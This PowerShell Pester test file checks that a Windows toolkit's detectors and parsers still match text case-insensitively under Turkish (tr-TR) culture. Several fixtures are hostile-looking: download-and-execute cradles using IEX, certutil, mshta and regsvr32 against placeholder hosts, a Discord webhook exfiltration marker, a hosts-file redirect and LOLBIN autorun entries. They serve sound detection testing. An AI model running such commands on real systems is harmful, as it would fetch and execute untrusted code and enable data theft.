#===========================================================================
# Tests - Turkish culture (tr-TR) case-insensitive matching
#===========================================================================
# Under tr-TR, culture-aware case folding maps 'I' to dotless 'ı' (U+0131), so
# -match, -like and [regex] IgnoreCase miss an upper-case 'I' in the input
# against a lower-case 'i' in the pattern, and the reverse. Every test below
# runs with CurrentCulture = tr-TR and feeds its function an input that the
# pre-fix code did not match.

BeforeAll {
    $script:repoRoot = (Resolve-Path (Join-Path $PSScriptRoot "..")).Path

    function Write-KaanUiLog { param($Level, $Component, $Message) $null = $Level, $Component, $Message  }

    # Nested and profile functions are not reachable by dot-sourcing their file, so their
    # source text is lifted out of the AST and defined here - the code under test, verbatim.
    function Get-KaanTrTestFunctionText {
        param (
            [Parameter(Mandatory)][string]$Path,
            [Parameter(Mandatory)][string]$Name
        )

        $tokens = $null
        $errors = $null
        $ast = [System.Management.Automation.Language.Parser]::ParseFile($Path, [ref]$tokens, [ref]$errors)
        if ($errors.Count -gt 0) {
            throw "Unable to parse $Path`: $($errors[0].Message)"
        }

        $functionAst = $ast.Find({
            param($node)
            $node -is [System.Management.Automation.Language.FunctionDefinitionAst] -and $node.Name -eq $Name
        }, $true)
        if (-not $functionAst) {
            throw "Unable to find function $Name in $Path."
        }
        return $functionAst.Extent.Text
    }
}

Describe "Turkish culture (tr-TR) case-insensitive matching" {
    BeforeEach {
        $script:savedCulture = [System.Threading.Thread]::CurrentThread.CurrentCulture
        [System.Threading.Thread]::CurrentThread.CurrentCulture = 'tr-TR'
    }

    AfterEach {
        [System.Threading.Thread]::CurrentThread.CurrentCulture = $script:savedCulture
    }

    Describe "tr-TR case folding" {
        It "reproduces the dotless-i trap on this runtime" {
            [System.Threading.Thread]::CurrentThread.CurrentCulture.Name | Should -Be 'tr-TR'
            ('DRIVERVER' -match 'driverver') | Should -BeFalse
            [regex]::IsMatch('DRIVERVER', 'driverver', 'IgnoreCase, CultureInvariant') | Should -BeTrue
        }
    }

    Describe "Win11 Creator INF parsing under tr-TR" {
        BeforeAll {
            $isoScriptPath = Join-Path $script:repoRoot "functions\private\Invoke-WinUtilISOScript.ps1"
            foreach ($name in 'Test-WinUtilISOStorageDriver', 'Get-WinUtilISODriverProvider', 'Get-WinUtilISODriverPackageVersion') {
                . ([scriptblock]::Create((Get-KaanTrTestFunctionText -Path $isoScriptPath -Name $name)))
            }
            $Logger = { param($Message) $null = $Message }
            $null = $Logger

            function New-KaanTrTestInf {
                [System.Diagnostics.CodeAnalysis.SuppressMessageAttribute('PSUseShouldProcessForStateChangingFunctions', '', Justification = 'Helper/test wrapper handles confirmation/DryRun explicitly or has no OS state mutation.')]
                param ([string]$Name, [string[]]$Lines)
                $path = Join-Path $TestDrive $Name
                [System.IO.File]::WriteAllText($path, ($Lines -join "`r`n"), [System.Text.Encoding]::ASCII)
                return [System.IO.FileInfo]$path
            }
        }

        It "treats Class=ScsiAdapter as a storage driver" {
            $inf = New-KaanTrTestInf -Name 'controller.inf' -Lines @('[Version]', 'Class=ScsiAdapter')
            Test-WinUtilISOStorageDriver -InfFile $inf | Should -BeTrue
        }

        It "still rejects a non-storage class" {
            $inf = New-KaanTrTestInf -Name 'network.inf' -Lines @('[Version]', 'Class=Net')
            Test-WinUtilISOStorageDriver -InfFile $inf | Should -BeFalse
        }

        It "reads the provider from an upper-case PROVIDER key" {
            $inf = New-KaanTrTestInf -Name 'device.inf' -Lines @('[Version]', 'Class=Net', 'PROVIDER=Contoso')
            Get-WinUtilISODriverProvider -InfFile $inf | Should -Be 'contoso'
        }

        It "reads the version from an upper-case DRIVERVER key" {
            $inf = New-KaanTrTestInf -Name 'caps.inf' -Lines @('[Version]', 'Class=Net', 'DRIVERVER=1/1/2021,2.0.0.0')
            (Get-WinUtilISODriverPackageVersion -InfFile $inf).Version | Should -Be ([version]'2.0.0.0')
        }
    }

    Describe "Invoke-KaanSystemDoctor WMI check under tr-TR" {
        BeforeAll {
            . (Join-Path $script:repoRoot "functions\public\Invoke-KaanSystemDoctor.ps1")
            # Shadows winmgmt.exe; functions resolve before applications. The two CDXML
            # cmdlets are shadowed too: Pester cannot build a mock proxy for them on 5.1.
            function winmgmt { $script:winmgmtOutput }
            function Clear-DnsClientCache { [CmdletBinding()] [System.Diagnostics.CodeAnalysis.SuppressMessageAttribute('PSAvoidOverwritingBuiltInCmdlets', '', Justification = 'Test shim is intentionally mocked by Pester.')] param() }
            function Get-PhysicalDisk { [CmdletBinding()] [System.Diagnostics.CodeAnalysis.SuppressMessageAttribute('PSAvoidOverwritingBuiltInCmdlets', '', Justification = 'Test shim is intentionally mocked by Pester.')] param() }
        }

        BeforeEach {
            Mock Get-Service { }
        }

        It "accepts winmgmt's English 'is consistent' as healthy" {
            $script:winmgmtOutput = 'WMI repository is consistent'
            (Invoke-KaanSystemDoctor -DryRun).WmiRepositoryHealthy | Should -BeTrue
        }

        It "does not accept 'is inconsistent' as healthy" {
            $script:winmgmtOutput = 'WMI repository is inconsistent'
            (Invoke-KaanSystemDoctor -DryRun).WmiRepositoryHealthy | Should -BeFalse
        }

        It "accepts the Turkish 'tutarlı' as healthy" {
            $script:winmgmtOutput = "WMI deposu tutarl$([char]0x131)"
            (Invoke-KaanSystemDoctor -DryRun).WmiRepositoryHealthy | Should -BeTrue
        }
    }

    Describe "Get-KaanDpcLatency counter parsing under tr-TR" {
        BeforeAll {
            . (Join-Path $script:repoRoot "functions\public\Get-KaanDpcLatency.ps1")
        }

        It "reads the interrupt counters from Get-Counter's lower-case paths" {
            Mock Get-Counter {
                [pscustomobject]@{
                    CounterSamples = @(
                        [pscustomobject]@{ Path = '\\kaan-pc\processor information(_total)\% dpc time'; CookedValue = 0.5 },
                        [pscustomobject]@{ Path = '\\kaan-pc\processor information(_total)\% interrupt time'; CookedValue = 1.25 },
                        [pscustomobject]@{ Path = '\\kaan-pc\processor information(_total)\dpcs queued/sec'; CookedValue = 120 },
                        [pscustomobject]@{ Path = '\\kaan-pc\processor information(_total)\interrupts/sec'; CookedValue = 4800 }
                    )
                }
            }

            $report = Get-KaanDpcLatency

            $report.InterruptTimePercent | Should -Be 1.25
            $report.InterruptRatePerSec | Should -Be 4800
            $report.DpcTimePercent | Should -Be 0.5
            $report.DpcRatePerSec | Should -Be 120
        }
    }

    Describe "Find-AppsByNameOrDescription under tr-TR" {
        BeforeAll {
            if (-not ("Windows.Visibility" -as [type])) {
                Add-Type @"
    namespace Windows
    {
        public enum Visibility
        {
            Visible,
            Collapsed
        }
    }
"@
            }
            . (Join-Path $script:repoRoot "functions\private\Find-AppsByNameOrDescription.ps1")
            . (Join-Path $script:repoRoot "functions\private\ConvertTo-WinUtilSearchKey.ps1")
        }

        AfterAll {
            $script:sync = $null
        }

        It "finds Rufus by the 'ISO' in its description when the user types 'iso'" {
            $rufus = [pscustomobject]@{ Tag = 'WPFInstallrufus'; Visibility = $null }
            $git = [pscustomobject]@{ Tag = 'WPFInstallgit'; Visibility = $null }
            $label = [pscustomobject]@{ Content = '- Utilities'; Tag = 'Utilities'; Visibility = $null }
            $wrapPanel = [pscustomobject]@{ Children = @($rufus, $git); Visibility = $null }
            $category = [pscustomobject]@{ Children = @($label, $wrapPanel); Visibility = $null }
            $script:sync = @{
                ItemsControl = [pscustomobject]@{ Items = @($category) }
                configs = @{
                    applicationsHashtable = @{
                        WPFInstallrufus = [pscustomobject]@{ Content = 'Rufus'; Description = 'Onyuklemeli USB surucu olusturma araci (Windows/Linux ISO).'; Category = 'Utilities' }
                        WPFInstallgit = [pscustomobject]@{ Content = 'Git'; Description = 'Distributed version control.'; Category = 'Utilities' }
                    }
                }
                AppCategoryAutoExpanded = @{}
            }

            Find-AppsByNameOrDescription -SearchString 'iso'

            $rufus.Visibility | Should -Be ([Windows.Visibility]::Visible)
            $git.Visibility | Should -Be ([Windows.Visibility]::Collapsed)
        }
    }

    Describe "Stealer Sentry V2 extension targets under tr-TR" {
        BeforeAll {
            . (Join-Path $script:repoRoot "functions\public\Invoke-KaanStealerSentryV2.ps1")
            # V2'nin WMI katmani; root\subscription bu testlerin konusu degil, bos doner
            function Get-KaanWmiPersistence { param([switch]$IncludeInfo) $null = $IncludeInfo  }
        }

        BeforeEach {
            $script:savedEnv = @{ LOCALAPPDATA = $env:LOCALAPPDATA; TEMP = $env:TEMP; USERPROFILE = $env:USERPROFILE }
            $fakeHome = Join-Path $TestDrive ([guid]::NewGuid().ToString('N'))
            $env:USERPROFILE = $fakeHome
            $env:LOCALAPPDATA = Join-Path $fakeHome 'Local'
            $env:TEMP = Join-Path $fakeHome 'Temp'
            $extensionDir = Join-Path $env:LOCALAPPDATA 'Google\Chrome\User Data\Default\Extensions\kaantrextension\1.0.0_0'
            $null = New-Item -ItemType Directory -Path $extensionDir -Force
            $manifest = '{"name":"Helper","version":"1.0.0","content_scripts":[{"matches":["https://*.ISBANK.COM.TR/*"],"js":["a.js"]}]}'
            [System.IO.File]::WriteAllText((Join-Path $extensionDir 'manifest.json'), $manifest, [System.Text.Encoding]::ASCII)
            Mock Get-ScheduledTask { }
            Mock Write-Host { }
        }

        AfterEach {
            foreach ($key in $script:savedEnv.Keys) { Set-Item -LiteralPath "env:$key" -Value $script:savedEnv[$key] }
        }

        It "flags a content script aimed at ISBANK written in capitals" {
            $report = Invoke-KaanStealerSentryV2

            $finding = @($report.SuspiciousExtensions | Where-Object { $_.ExtensionId -eq 'kaantrextension' })
            $finding.Count | Should -Be 1
            $finding[0].Risks | Should -Match 'Hassas URL'
            $finding[0].RiskLevel | Should -Be 'Critical'
        }
    }

    Describe "KaanProfile commands under tr-TR" {
        BeforeAll {
            $profilePath = Join-Path $script:repoRoot "assets\KaanProfile.ps1"
            $script:trProfileFns = @(
                'Initialize-ArsenikTheme', 'Get-ArsenikColor', 'Format-ArsenikTruncate',
                'Write-ArsenikBanner', 'Write-ArsenikSection', 'Write-ArsenikSectionEnd',
                'Write-ArsenikKV', 'Format-ArsenikBadge', 'Remove-ArsenikAnsiAndSpinner',
                'Format-ArsenikCliArgument', 'Test-ArsenikUserPortablePackage',
                'Get-ArsenikWingetUpgradeList', 'Test-KaanProfileElevated', 'guncelle', 'betik-incele', 'stealer-tara'
            )
            foreach ($name in $script:trProfileFns) {
                . ([scriptblock]::Create((Get-KaanTrTestFunctionText -Path $profilePath -Name "global:$name")))
            }

            function global:Invoke-ArsenikCliProcess {
                param([string]$FilePath, [string[]]$ArgumentList, [int]$TimeoutSeconds = 180)
                $null = $FilePath, $ArgumentList, $TimeoutSeconds
                return [pscustomobject]@{
                    ExitCode    = 0
                    TimedOut    = $false
                    Output      = @(
                        'Name                Id                       Version  Available  Source',
                        '---------------------------------------------------------------------------',
                        'IrfanView (64-bit)  IrfanSkiljan.IrfanView   4.66     4.67       winget',
                        '1 upgrades available.'
                    ) -join "`r`n"
                    Error       = ''
                    CombinedLog = ''
                    Diagnostic  = 'Basarili'
                }
            }
        }

        AfterAll {
            foreach ($name in ($script:trProfileFns + @('Invoke-ArsenikCliProcess'))) {
                Remove-Item -LiteralPath "function:global:$name" -ErrorAction SilentlyContinue
            }
        }

        It "guncelle finds IrfanSkiljan.IrfanView when asked for 'irfanview'" {
            Mock Get-Command -ParameterFilter { $Name -contains 'winget.exe' } {
                [pscustomobject]@{ Source = 'winget.exe'; Name = 'winget.exe' }
            }

            $output = guncelle irfanview -DryRun 6>&1 | Out-String

            $output | Should -Match ([regex]::Escape('IrfanSkiljan.IrfanView'))
            $output | Should -Not -Match 'eslesen guncellenebilir paket bulunamadi'
        }

        It "betik-incele flags a lower-case 'invoke-expression'" {
            $scriptPath = Join-Path $TestDrive 'dropper.ps1'
            [System.IO.File]::WriteAllText($scriptPath, '$u = "http://example.invalid/a"; invoke-expression (irm $u)', [System.Text.Encoding]::ASCII)

            $output = betik-incele $scriptPath 6>&1 | Out-String

            $output | Should -Match 'Dinamik calistirici'
        }

        It "betik-incele flags exfil markers written in capitals" {
            $scriptPath = Join-Path $TestDrive 'exfil.ps1'
            $text = 'irm "https://DISCORD.COM/api/webhooks/1/x/"; [CONVERT]::FROMBASE64STRING($b); gci $env:APPDATA\ATOMIC'
            [System.IO.File]::WriteAllText($scriptPath, $text, [System.Text.Encoding]::ASCII)

            $output = betik-incele $scriptPath 6>&1 | Out-String

            $output | Should -Match 'Discord Webhook'
            $output | Should -Match 'Base64'
            $output | Should -Match 'Kripto cuzdan'
        }

        It "stealer-tara flags a Discord core module that only mentions PASTEBIN.COM" {
            $core = Join-Path $TestDrive 'index.js'
            [System.IO.File]::WriteAllText($core, 'fetch("https://PASTEBIN.COM/raw/abc")', [System.Text.Encoding]::ASCII)
            $script:coreFile = $core
            Mock Get-ChildItem { [pscustomobject]@{ FullName = $script:coreFile; Name = 'index.js' } } -ParameterFilter { $Path -like '*discord_desktop_core*' }
            Mock Get-ChildItem { }
            Mock Test-Path { $false }

            $output = stealer-tara 6>&1 | Out-String

            $output | Should -Match 'token grabber izi'
        }

        It "stealer-tara flags an upper-case WSCRIPT.EXE autorun" {
            Mock Get-ChildItem { }
            Mock Test-Path { $Path -eq 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run' }
            Mock Get-ItemProperty { [pscustomobject]@{ Updater = 'C:\WINDOWS\SYSTEM32\WSCRIPT.EXE //B //NOLOGO C:\ProgramData\u.vbs' } }

            $output = stealer-tara 6>&1 | Out-String

            $output | Should -Match 'SUPHELI AUTORUN: Updater'
        }

        It "stealer-tara flags a hosts redirect written in capitals" {
            Mock Get-ChildItem { }
            Mock Test-Path { "$Path".EndsWith('\drivers\etc\hosts', [StringComparison]::OrdinalIgnoreCase) }
            Mock Get-Content { '203.0.113.7    DISCORD.COM' } -ParameterFilter { "$Path".EndsWith('\drivers\etc\hosts', [StringComparison]::OrdinalIgnoreCase) }

            $output = stealer-tara 6>&1 | Out-String

            $output | Should -Match 'sahte yonlendirme: 203\.0\.113\.7'
        }
    }

    Describe "Invoke-KaanStealerSentryV2 under tr-TR" {
        BeforeAll {
            . (Join-Path $script:repoRoot "functions\public\Invoke-KaanStealerSentryV2.ps1")
            # V2'nin WMI katmani; root\subscription bu testlerin konusu degil, bos doner
            function Get-KaanWmiPersistence { param([switch]$IncludeInfo) $null = $IncludeInfo  }

            function New-KaanTrTestTask {
                [System.Diagnostics.CodeAnalysis.SuppressMessageAttribute('PSUseShouldProcessForStateChangingFunctions', '', Justification = 'Helper/test wrapper handles confirmation/DryRun explicitly or has no OS state mutation.')]
                param ([string]$Name, [string]$Execute, [string]$Arguments = '')
                [pscustomobject]@{
                    TaskName  = $Name
                    TaskPath  = '\'
                    State     = 'Ready'
                    Author    = 'Contoso'
                    Principal = [pscustomobject]@{ UserId = 'kaan' }
                    Actions   = @([pscustomobject]@{ Execute = $Execute; Arguments = $Arguments })
                }
            }
        }

        BeforeEach {
            Mock Write-Host { }
            Mock Get-ChildItem { }
            Mock Get-ScheduledTask { }
            Mock Get-ScheduledTaskInfo { }
            Mock Test-Path { $LiteralPath -eq 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run' }
            Mock Get-ItemProperty { }
        }

        It "flags an upper-case IEX download cradle in a Run value" {
            Mock Get-ItemProperty -ParameterFilter { $LiteralPath -eq 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run' } {
                [pscustomobject]@{ Updater = "powershell.exe -nop -c `"IEX (New-Object Net.WebClient).DownloadString('http://example.invalid/a')`"" }
            }

            $report = Invoke-KaanStealerSentryV2 -DryRun

            @($report.ObfuscatedAutoruns).Count | Should -Be 1
            $report.ObfuscatedAutoruns[0].Detections | Should -Match 'IEX \+ New-Object'
        }

        It "flags scheduled tasks whose upper-case paths and switches hide from the old match" {
            Mock Get-ScheduledTask {
                New-KaanTrTestTask -Name 'PublicDrop' -Execute 'C:\USERS\PUBLIC\upd.exe'
                New-KaanTrTestTask -Name 'HiddenShell' -Execute 'powershell.exe' -Arguments '-NoProfile -WindowStyle HIDDEN -File C:\x.ps1'
                New-KaanTrTestTask -Name 'Lolbin' -Execute 'C:\WINDOWS\SYSTEM32\CERTUTIL.EXE' -Arguments '-urlcache -f http://example.invalid/a a.exe'
            }

            $report = Invoke-KaanStealerSentryV2 -DryRun
            $tasks = @{}
            foreach ($finding in $report.SuspiciousScheduledTasks) { $tasks[$finding.TaskName] = $finding.Risks }

            $tasks['PublicDrop'] | Should -Match 'Gecici/supheli dizinden'
            $tasks['HiddenShell'] | Should -Match 'gizli pencere'
            $tasks['Lolbin'] | Should -Match 'LOLBIN'
        }
    }

    Describe "Invoke-KaanEndpointHardening exclusion cleanup under tr-TR" {
        BeforeAll {
            . (Join-Path $script:repoRoot "functions\public\Invoke-KaanEndpointHardening.ps1")
            # The cleanup decides with Test-KaanRiskyExclusionPath and records what it removes first
            . (Join-Path $script:repoRoot "functions\private\Set-KaanEndpointState.ps1")
            # Shadow the Defender cmdlets so the test never touches the real preferences.
            function Get-MpPreference { [CmdletBinding()] [System.Diagnostics.CodeAnalysis.SuppressMessageAttribute('PSAvoidOverwritingBuiltInCmdlets', '', Justification = 'Test shim is intentionally mocked by Pester.')] param() }
            function Remove-MpPreference { [CmdletBinding()] [System.Diagnostics.CodeAnalysis.SuppressMessageAttribute('PSAvoidOverwritingBuiltInCmdlets', '', Justification = 'Test shim is intentionally mocked by Pester.')] [System.Diagnostics.CodeAnalysis.SuppressMessageAttribute('PSUseShouldProcessForStateChangingFunctions', '', Justification = 'Helper/test wrapper handles confirmation/DryRun explicitly or has no OS state mutation.')] param([string[]]$ExclusionPath) $null = $ExclusionPath  }
        }

        It "removes a whole-drive I:\ exclusion" {
            Mock Get-MpPreference { [pscustomobject]@{ ExclusionPath = @('I:\', 'D:\Games') } }
            Mock Remove-MpPreference { }
            Mock Save-KaanEndpointState { $true }

            Invoke-KaanEndpointHardening -AsrRuleKeys @() -ClearRiskyExclusions | Out-Null

            Should -Invoke Save-KaanEndpointState -Times 1 -Exactly -ParameterFilter { @($ExclusionPaths) -contains 'I:\' }
            Should -Invoke Remove-MpPreference -Times 1 -Exactly -ParameterFilter { $ExclusionPath -contains 'I:\' }
            Should -Invoke Remove-MpPreference -Times 0 -Exactly -ParameterFilter { $ExclusionPath -contains 'D:\Games' }
        }
    }

    Describe "Test-KaanHealthCheck encrypted DNS detection" -ForEach @(
        @{ Culture = 'tr-TR' },
        @{ Culture = 'en-US' }
    ) {
        BeforeAll {
            . (Join-Path $script:repoRoot "functions\public\Test-KaanHealthCheck.ps1")
        }

        BeforeEach {
            $script:savedTestCulture = [System.Threading.Thread]::CurrentThread.CurrentCulture
            [System.Threading.Thread]::CurrentThread.CurrentCulture = [System.Globalization.CultureInfo]::GetCultureInfo($Culture)
        }

        AfterEach {
            [System.Threading.Thread]::CurrentThread.CurrentCulture = $script:savedTestCulture
        }

        It "correctly identifies '<Protocol>' as encrypted under <Culture>" -TestCases @(
            @{ Protocol = 'quic' },
            @{ Protocol = 'QUIC' },
            @{ Protocol = 'Quic' },
            @{ Protocol = 'doh' },
            @{ Protocol = 'DOH' },
            @{ Protocol = 'DoH' },
            @{ Protocol = 'dot' },
            @{ Protocol = 'DOT' },
            @{ Protocol = 'doq' },
            @{ Protocol = 'DOQ' },
            @{ Protocol = 'https' },
            @{ Protocol = 'HTTPS' },
            @{ Protocol = 'tls' },
            @{ Protocol = 'TLS' }
        ) {
            Mock Invoke-RestMethod { [pscustomobject]@{ protocol = $Protocol } }

            $health = Test-KaanHealthCheck
            $dns = $health.Results | Where-Object { $_.Name -eq 'DNS sifreleme canli dogrulama' }

            $dns.Status | Should -Be 'PASS'
            $dns.Summary | Should -BeLike "DNS trafigi sifreli: $Protocol"
        }

        It "flags unencrypted protocol '<Protocol>' as FAIL under <Culture>" -TestCases @(
            @{ Protocol = 'udp' },
            @{ Protocol = 'plain' },
            @{ Protocol = 'tcp' }
        ) {
            Mock Invoke-RestMethod { [pscustomobject]@{ protocol = $Protocol } }

            $health = Test-KaanHealthCheck
            $dns = $health.Results | Where-Object { $_.Name -eq 'DNS sifreleme canli dogrulama' }

            $dns.Status | Should -Be 'FAIL'
            $dns.Summary | Should -BeLike 'DNS duz metin (UDP/53) gidiyor*'
        }
    }

    Describe "Invoke-KaanStealerHunter LOLBIN persistence" -ForEach @(
        @{ Culture = 'tr-TR' },
        @{ Culture = 'en-US' }
    ) {
        BeforeAll {
            . (Join-Path $script:repoRoot "functions\public\Invoke-KaanStealerHunter.ps1")
            . (Join-Path $script:repoRoot "functions\private\Get-KaanCanaryDecoyPlan.ps1")
            . (Join-Path $script:repoRoot "functions\private\ConvertTo-KaanRoundtripUtcText.ps1")
        }

        BeforeEach {
            $script:savedTestCulture = [System.Threading.Thread]::CurrentThread.CurrentCulture
            [System.Threading.Thread]::CurrentThread.CurrentCulture = [System.Globalization.CultureInfo]::GetCultureInfo($Culture)
            $script:runValue = ''
            Mock Get-CimInstance { @() } -ParameterFilter { $ClassName -eq 'Win32_Process' }
            Mock Test-Path { $LiteralPath -eq 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run' }
            Mock Get-ItemProperty { [pscustomobject]@{ Malicious = $script:runValue } }
        }

        AfterEach {
            [System.Threading.Thread]::CurrentThread.CurrentCulture = $script:savedTestCulture
        }

        It "flags LOLBIN autorun entry '<Command>' as suspicious persistence under <Culture>" -TestCases @(
            @{ Command = 'C:\WINDOWS\SYSTEM32\WSCRIPT.EXE //B C:\USERS\PUBLIC\DROPPER.VBS' },
            @{ Command = 'C:\Windows\System32\wscript.exe //b C:\Users\Public\dropper.vbs' },
            @{ Command = 'C:\WINDOWS\SYSTEM32\CSCRIPT.EXE C:\USERS\PUBLIC\SCRIPT.JS' },
            @{ Command = 'C:\Windows\System32\cscript.exe C:\Users\Public\script.js' },
            @{ Command = 'C:\WINDOWS\SYSTEM32\MSHTA.EXE http://example.com/a.hta C:\USERS\PUBLIC\a' },
            @{ Command = 'C:\WINDOWS\SYSTEM32\RUNDLL32.EXE C:\USERS\PUBLIC\PAYLOAD.DLL,Entry' },
            @{ Command = 'C:\WINDOWS\SYSTEM32\REGSVR32.EXE /s /u /i:http://example.com/a C:\USERS\PUBLIC\scrobj.dll' },
            @{ Command = 'wscript.exe C:\Users\test\AppData\Local\Temp\dropper.vbs' },
            @{ Command = 'WSCRIPT.EXE C:\USERS\TEST\APPDATA\LOCAL\TEMP\DROPPER.VBS' },
            @{ Command = 'cscript.exe C:\ProgramData\evil.js' },
            @{ Command = 'CSCRIPT.EXE C:\PROGRAMDATA\EVIL.JS' }
        ) {
            $script:runValue = $Command
            $findings = @(Invoke-KaanStealerHunter | Where-Object Category -eq 'Zararli Baslangic Kaliciligi')

            $findings.Count | Should -Be 1
            $findings[0].Target | Should -Be 'Malicious'
            $findings[0].Path | Should -Be $Command
            $findings[0].Severity | Should -Be 'Yuksek'
        }

        It "does not flag benign autorun '<Command>' under <Culture>" -TestCases @(
            @{ Command = 'notepad.exe C:\Users\Public\readme.txt' },
            @{ Command = 'calc.exe' },
            @{ Command = 'C:\Program Files\App\app.exe' }
        ) {
            $script:runValue = $Command
            $findings = @(Invoke-KaanStealerHunter | Where-Object Category -eq 'Zararli Baslangic Kaliciligi')

            $findings.Count | Should -Be 0
        }
    }
}
